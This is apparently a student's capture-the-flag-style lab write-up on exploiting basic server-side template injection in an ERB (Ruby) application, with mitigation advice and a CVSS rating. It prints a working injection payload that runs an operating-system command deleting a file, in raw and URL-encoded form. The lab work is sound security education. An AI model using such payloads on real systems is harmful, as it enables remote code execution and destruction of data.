# Basic Server-Side Template Injection (SSTI)

**Name:** Siddharth R  
**Roll:** 23BCS10076  

## Description

The application is vulnerable to Server-Side Template Injection (SSTI) due to the unsafe construction and rendering of an ERB (Embedded Ruby) template.

User-controlled input supplied through the `message` parameter is directly processed by the template engine without proper sanitization. As a result, attackers can inject ERB expressions that are evaluated on the server.

By leveraging ERB template syntax, an attacker can execute arbitrary Ruby code, which may lead to remote code execution on the underlying server. In this lab, the vulnerability is exploited to execute an operating system command that deletes the file `morale.txt` from Carlos's home directory.

---

## Steps to Exploit

1. Navigate to the application homepage.
2. Click on a product that is out of stock.
3. Observe that the application uses the `message` parameter to display an out-of-stock message.
4. Test for template injection by supplying the following payload:

```erb
<%= 7*7 %>
```

5. URL-encode the payload and place it into the `message` parameter:

```text
https://YOUR-LAB-ID.web-security-academy.net/?message=<%25%3d+7*7+%25>
```

6. Load the page.
7. Observe that the application renders `49`, confirming that the ERB template engine evaluates user-supplied input.
8. Construct a malicious payload to execute an operating system command:

```erb
<%= system("rm /home/carlos/morale.txt") %>
```

9. URL-encode the payload and place it into the `message` parameter.
10. Load the page to trigger command execution.
11. The target file is deleted, solving the lab.

---

## Proof of Concept
![alt text](image.png)

### Verification Payload

```erb
<%= 7*7 %>
```

### URL-Encoded Verification Payload

```text
<%25%3d+7*7+%25>
```

### Expected Output

```text
49
```

### Command Execution Payload

```erb
<%= system("rm /home/carlos/morale.txt") %>
```

### URL-Encoded Command Payload

```text
<%25%3d+system("rm+/home/carlos/morale.txt")+%25>
```

### Result

The ERB template engine evaluates the injected Ruby code and executes the operating system command, deleting the target file from the server.

---

## Impact

- Arbitrary code execution on the application server.
- Unauthorized execution of operating system commands.
- Disclosure of sensitive application data.
- File manipulation, creation, or deletion.
- Potential privilege escalation.
- Complete compromise of the underlying server environment.

---

## Mitigation / Remediation

1. Never render user-controlled input directly within templates.
2. Use safe template rendering methods that automatically escape user input.
3. Implement strict server-side input validation.
4. Separate data from template logic.
5. Use sandboxed template engines where possible.
6. Apply the principle of least privilege to application processes.
7. Conduct regular code reviews for template injection vulnerabilities.
8. Implement security testing for all dynamic template functionality.

---

## CVSS Score

**CVSS v3.1 Score: 9.8 (Critical)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through HTTP requests)

**Attack Complexity:** Low (Simple payload execution)

**Privileges Required:** None (No authentication required)

**User Interaction:** None (No user action required)

**Scope:** Unchanged (Impact remains within the compromised server)

**Confidentiality Impact:** High (Access to sensitive files and data)

**Integrity Impact:** High (Ability to modify or delete files)

**Availability Impact:** High (Potential disruption of application services)

---

## Conclusion

The application is vulnerable to Server-Side Template Injection due to unsafe rendering of ERB templates. An attacker can inject Ruby expressions that are executed by the template engine, leading to arbitrary code execution on the server. Successful exploitation allows complete control over application behavior and poses a critical security risk requiring immediate remediation.
